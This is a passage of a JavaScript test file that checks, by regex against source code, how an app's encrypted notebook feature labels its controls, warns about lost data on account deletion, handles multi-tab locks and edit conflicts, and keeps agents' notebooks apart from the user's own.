  assert.match(agent, /\{notebook\.js,notebook-core\.js,notebook-md\.js\}/, 'the agent takes the notebook, its core and its checklists, no screen');
  assert.doesNotMatch(agent, /notebook-(ui|folder)\.js/, 'no screen');
});

test('the Notebook says plainly what it does, and what is at stake, before anyone acts', async () => {
  const ui = await read('../notebook-ui.js');
  for (const label of ['Notebook', 'New page', 'New shelf', 'Edit', 'Done', 'Move to…', 'Tags', 'Search', 'Bin', 'Restore', 'Versions', 'Restore this version',
    'Keep a folder', 'Reconnect folder', 'Export', 'Recovery key', 'Save to a passkey', 'Show the code', 'Open with a recovery key',
    'Saved', 'Saving…', 'Kept on this device; not on the den yet']) {
    assert.ok(ui.includes(`>${label}<`) || ui.includes(`'${label}'`) || ui.includes(`? '${label}'`) || ui.includes(`${label}\${tip(`), `label: ${label}`);
  }
  // The recovery prompt's disclosure, inline (not behind an "i").
  assert.match(ui, /export const DISCLOSE = 'The den cannot read your notebook and cannot open it for you\. If you lose every device and have no recovery key, your notebook is gone\.';/);
  assert.match(ui, /<p class="nb-disclose">\$\{esc\(DISCLOSE\)\}<\/p>/);
  // Why changes wait (429, 507, offline) is behind the status line's "i".
  assert.match(ui, /Kept on this device; not on the den yet\$\{tip\(why\(\)\)\}/);
  assert.match(ui, /if \(trouble !== 'large'\) return REASON\[trouble\] \|\| REASON\.unsent;/);
  // A page or index the den will not take (413, note_max) says so instead.
  assert.match(ui, /'The notebook\\'s index is too large for the den\.'/);
  assert.match(ui, /`This page is too large for the den \(\$\{mb\}\)\./);
  // A tab that does not hold the notebook says so, and cannot write.
  assert.match(ui, /const ELSEWHERE = 'The notebook is open in another tab\.';/);
  // A notebook key linked in while another tab holds the notebook waits, and says so.
  assert.match(ui, /const WAITING = 'A notebook from your other device is waiting; it opens when this tab has the notebook\.';/);
  assert.match(ui, /nbook\.readOnly \? esc\(nbook\.pending \? `\$\{ELSEWHERE\} \$\{WAITING\}` : ELSEWHERE\)/);
  // The versions list, drawn after the rest, is locked too.
  assert.match(ui.slice(ui.indexOf('async function toggleVersions(')), /data-restore-version[^\n]*\n[^\n]*\n\s*drawLock\(\);/);
  // Nothing the page's policy refuses: no style attributes, no inline handlers.
  assert.doesNotMatch(ui, /style=|\.style\.|\son[a-z]+="/);
  // Markdown that cannot be drawn shows the page's words as they are.
  assert.match(ui, /catch \{[^}]*box\.textContent = text;/s);
  const den = await read('../den-ui.js');
  assert.match(den, /const NOTEBOOK_GOES = "Your notebook's pages are deleted from the den too\. Export it first to keep a copy\.";/);
  // Delete account is per device: the notebook leaves the den only when no linked device uses it.
  assert.match(den, /const NOTEBOOK_STAYS = 'Your linked devices keep the notebook\.';/);
  const del = den.slice(den.indexOf('deleteButton.onclick'), den.indexOf("heading: 'Delete your account?'"));
  assert.match(del, /const linked = den\.linkedTo\(den\.me\.key\)\.length > 0;\s*(\/\/[^\n]*\n\s*)*const asked = den\.notebook\?\.ix\?\.id \?\? null;\s*(\/\/[^\n]*\n\s*)*const waiting = await settleNotebook\(linked, deleteButton\);\s*(\/\/[^\n]*\n\s*)*const shared = linked && !waiting;\s*const has = !!\(notebook && den\.notebook\?\.nbKey\);/, 'with a linked device, sent first; with a key still waiting, not shared');
  // The notebook deleted is the one the dialog was about, never one taken since.
  assert.match(del, /const asked = den\.notebook\?\.ix\?\.id \?\? null;/);
  assert.ok(del.indexOf('const asked = ') < del.indexOf('await settleNotebook('), 'read before the settle, so a key taken during it is refused');
  // create()'s own load in the queue too, so it never runs inside an adopt or take.
  assert.match(await read('../notebook.js'), /if \(await this\.serial\(\(\) => this\.load\(\)\)\) return;/);
  // The start-up load in the notebook's queue, like the lock handover's.
  assert.match(await read('../den.js'), /await this\.notebook\.serial\(\(\) => this\.notebook\.load\(\)\);/);
  assert.match(den, /if \(goes\) \{ gone = true; await den\.notebook\.deleteAll\(asked\); \}/);
  // No notebook before the settle is said as null, so one taken during it is refused too.
  assert.match(del, /const asked = den\.notebook\?\.ix\?\.id \?\? null;/);
  // With a linked device, changes not on the den yet are said to go: the linked devices never get them.
  assert.match(del, /const lines = has \? \[shared \? NOTEBOOK_STAYS : NOTEBOOK_GOES, \.\.\.\(shared && den\.notebook\.unsent\(\) > 0 \? \[UNSENT_GOES\] : \[\]\), \.\.\.\(await agentsUnsent\(\) \? \[AGENTS_UNSENT_GOES\] : \[\]\)\] : \[\];/);
  assert.match(del, /more = has \? \{ text: lines\.join\(' '\), button: 'Export'/);
  assert.match(den, /const goes = has && !shared;/);
  // The flag before the wait: a deleteAll failing part way is put back up too.
  assert.match(den, /if \(goes\) \{ gone = true; await den\.notebook\.deleteAll\(asked\); \}\s*await den\.deleteAccount\(\);/, 'the notebook leaves the den before the account does');
  assert.match(den, /if \(gone\) await den\.notebook\.resend\(\)/, 'and goes back up when the account stays');
  // Read again from kv in a tab that does not hold the notebook; a flush waited on 5 s at most.
  const settle = den.slice(den.indexOf('async function settleNotebook('), den.indexOf('const forgetButton'));
  assert.match(settle, /if \(n\.readOnly\) await n\.reload\(\);/, 'one at a time with the lock handover');
  assert.match(settle, /await n\.takePending\(\)\.catch/, 'a waiting key taken first');
  assert.match(settle, /new Promise\(\(r\) => setTimeout\(r, 5000\)\)/);
  // The button held, and the wait said, meanwhile.
  assert.match(settle, /button\.disabled = true;\s*status\('Checking the notebook…', true\);/);
  assert.match(settle, /finally \{ button\.disabled = false; status\(''\); \}/);
  assert.match(settle, /return !!\(await n\.kv\.get\('nb:pending-key'\)\);/);
  // Forget this device says what of the notebook goes with it, with Export at hand.
  const forget = den.slice(den.indexOf("forgetButton.onclick"), den.indexOf("heading: 'Forget this device?'"));
  assert.match(forget, /const waiting = await settleNotebook\(true, forgetButton\);\s*if \(notebook && den\.notebook\?\.nbKey\)/);
  assert.match(forget, /if \(den\.notebook\.unsent\(\) > 0\) lost\.push\(UNSENT_GOES\);/);
  assert.match(forget, /if \(!\(await den\.kv\.get\('nb:keyed'\)\) && \(waiting \|\| !den\.linkedTo\(den\.me\.key\)\.length\)\) lost\.push\(NO_KEY_GOES\);/);
  assert.match(den, /heading: 'Forget this device\?'.*danger: true, more \}/);
  // Explanations in a dialog sit behind an "i", not in its text.
  assert.match(ui, /text: 'Separated by commas\.', tip: 'A tag shows its pages from every shelf\.'/);
  assert.match(ui, /text: 'Pages on this device move into that notebook\.', tip: 'The code you saved: 11 groups of 5\.'/);
  assert.match(den, /if \(event === 'notebook'\) notebook\?\.on\(d\);/, "the notebook's events reach its screen");
});

test('the editor never saves over a page changed elsewhere, and never drops what was typed', async () => {
  const ui = await read('../notebook-ui.js');
  const save = ui.slice(ui.indexOf('async function saveOne('), ui.indexOf('async function followEditor('));
  // Written only while the page is as the editor last saw or wrote it; otherwise beside it.
  assert.match(save, /if \(now && \(same\(editorBase, id, now\) \|\| same\(tried, id, now\)\)\) \{/);
  assert.match(save, /'\(copy from this device\)'/);
  // With no words of its own since, a page changed elsewhere is just shown: no copy of old text.
  assert.ok(save.indexOf('if (now && same(editorBase, id, job)) { refill(id, now); return; }') < save.indexOf('nbook.newPage('));
  // A copy is reused only until the editor shows the page again; words typed meanwhile stay pending until kept there.
  assert.match(ui, /function refill\(id, p\) \{\s*editorBase = \{ id, title: p\.title, text: p\.text \};\s*copyFor\.delete\(id\);/);
  assert.match(save, /await nbook\.edit\(to, into\(later\)\);\s*if \(pending === later\) pending = null;/);
  // A conflict while editing marks the copy the editor's words go to; it drops nothing pending.
  const follow = ui.slice(ui.indexOf('async function followEditor('));
  assert.match(follow, /if \(t && \(saving \|\| pending \|\| !editorBase \|\| t\.value !== editorBase\.text \|\| ti\.value !== editorBase\.title\)\) copyFor\.set\(openId, d\.id\);/);
  // The editor drawn with the page: a copy made before it was drawn is not reused.
  assert.match(ui, /editorBase = \{ id, title: p\.title \|\| '', text: p\.text \|\| '' \};\s*\/\/[^\n]*\n\s*copyFor\.delete\(id\);/);
  assert.doesNotMatch(ui, /pending = null;\s*if \(!nbook\.index/);
  // A failed save stays pending and is tried again.
  assert.match(ui, /retryTimer = setTimeout\(runSaves, 3000\);/);
  assert.match(ui, /if \(pending === job\) pending = null;/);
  // Version numbers from the den reach the page only as whole numbers.
  assert.match(ui, /filter\(\(v\) => Number\.isInteger\(v\.version\) && v\.version > 0\)/);
});

test("the Notebook switches to an agent's notebook and shows a backlog; what is the person's own stays their own", async () => {
  const ui = await read('../notebook-ui.js');
  for (const label of ['My notebook', 'Backlog', 'No open items.', 'Not on the den any more']) assert.ok(ui.includes(label), `label: ${label}`);
  // An agent's chip is marked as an agent's, so a nickname cannot pass for "My notebook".
  assert.match(ui, /<span class="nb-book-tag">agent<\/span>/);
  assert.match(ui, /aria-label="\$\{esc\(name\)\}, agent's notebook"/);
  // An agent's notebook: its own prefix and Web Lock, opened once.
  assert.match(ui, /new Notebook\(den, \{ prefix: `nba:\$\{key\}:`, key: a\.nbKey \}\)/);
  assert.match(ui, /nb\.held = nb\.hold\(den\.notebookLock\);/);
  assert.match(ui, /nb\.ready = Promise\.all\(\[nb\.held, nb\.ready\?\.catch\(\(\) => \{\}\)\]\)\.then\(\(\) => nb\.serial\(\(\) => nb\.load\(\)\)\)/);
  // Switching keeps the editor's words in the notebook they belong to first.
  const show = ui.slice(ui.indexOf('async function showBook('), ui.indexOf('function drawList('));
  assert.ok(show.indexOf('if (!await settle()) return unsaved();') > 0 && show.indexOf('if (!await settle()) return unsaved();') < show.indexOf('nbook = to;'));
  // An agent no longer listed (removed here or on a linked device) leaves the switcher, own's in front.
  assert.match(ui, /if \(front && !a\) showBook\(''\)/);
  // Events say which notebook they come from; the screen routes them.
  assert.match(await read('../notebook.js'), /\.\.\.\(this\.prefix !== 'nb:' \? \{ nb: this\.prefix \} : \{\}\)/);
  assert.match(ui, /const from = d\.nb \|\| own\.prefix;/);
  // The recovery key, its prompt, recovery, the folder and den-ui's Export are only ever own's.
  assert.match(ui, /recoveryCode\(own\.nbKey\)/);
  assert.match(ui, /saveNotebookKey\(own\.nbKey,/);
  assert.match(ui, /await own\.recover\(code\);/);
  assert.match(ui, /if \(nbook !== own \|\| !id \|\| promptedFor === id/);
  assert.match(ui, /folder\.write\(layout\(own\.index, await allPages\(false, own\)\)\)/);
  assert.match(ui, /exportZip: \(\) => exportZip\(own, true\),/);
  // A box ticked, on the page or in the backlog, changes no words: the page keeps its writer.
  assert.match(ui, /await nbook\[done \? 'tick' : 'untick'\]\(openId, n, text\);/);
  // A page's box carries the item it was drawn for: a stale drawing is refused, a missing item said.
  assert.match(ui, /c\.dataset\.text = items\[Number\(c\.dataset\.n\)\]\?\.text \?\? '';/);
  assert.match(ui, /if \(n\) tick\(Number\(n\.dataset\.n\), n\.dataset\.text \?\? '', n\.checked\);/);
  assert.match(ui, /say\('That item is no longer on the page\.', true\)/);
  // An item changed since the page was drawn: said on the page as a page says it (the backlog keeps notebook.js's words).
  assert.match(ui, /if \(e\.changed\) say\('That item changed; try again\.', true\);/);
  // An agent's notebook whose load failed is read again on the next try.
  assert.match(ui, /if \(!nb\.ready \|\| nb\.failed \|\| nb\.given !== a\.nbKey\) \{/);
  // Forget and Delete account: the agents' notebooks opened, their changes sent (5 s at most), what is unsent said, and in the Export.
  const den = await read('../den-ui.js');
  const settle = den.slice(den.indexOf('async function settleNotebook('), den.indexOf('const forgetButton'));
  assert.match(settle, /await notebook\.openAgents\(\);\s*await Promise\.all\(notebook\.agentBooks\(\)\.map\(\(b\) => \(b\.readOnly \? b\.reload\(\) : b\.flush\(\)\)\.catch/);
  assert.ok(settle.indexOf('notebook.openAgents()') < settle.indexOf('setTimeout(r, 5000)'), 'inside the 5 s race');
  assert.match(den, /const AGENTS_UNSENT_GOES = "Changes to your agents' notebooks that are not on the den yet are deleted with this device\.";/);
  assert.match(den, /if \(await agentsUnsent\(\)\) lost\.push\(AGENTS_UNSENT_GOES\);/);
  // What kv holds for every listed agent counts too: one still opening when the 5 s ran out is not missed.
  assert.match(den, /if \(notebook\.agentBooks\(\)\.some\(\(b\) => b\.unsent\(\) > 0\)\) return true;\s*return den\.notebook\.agentsUnsent\(\)/);
  assert.match(ui, /const agents = all \? \[\.\.\.agentBooks\.values\(\)\]\.filter\(\(b\) => b\.nbKey\) : \[\];/);
  // The agent names its folder: made a safe one (notebook-folder clean), once each, its device's name when none is left.
  assert.match(ui, /const name = unique\(taken, clean\(agentName\(b\.agent\), `m-\$\{b\.agent\.slice\(0, 20\)\}`\), ''\);/);
  assert.match(ui, /await nb\[box\.checked \? 'tick' : 'untick'\]\(i\.page, i\.n, i\.text\);/);
  assert.doesNotMatch(ui, /toggleCheck/);
  // The backlog's boxes cannot be pressed in a tab that does not hold the notebook.
  assert.match(ui, /\.nb-backlog input\[type="checkbox"\]';/);
});
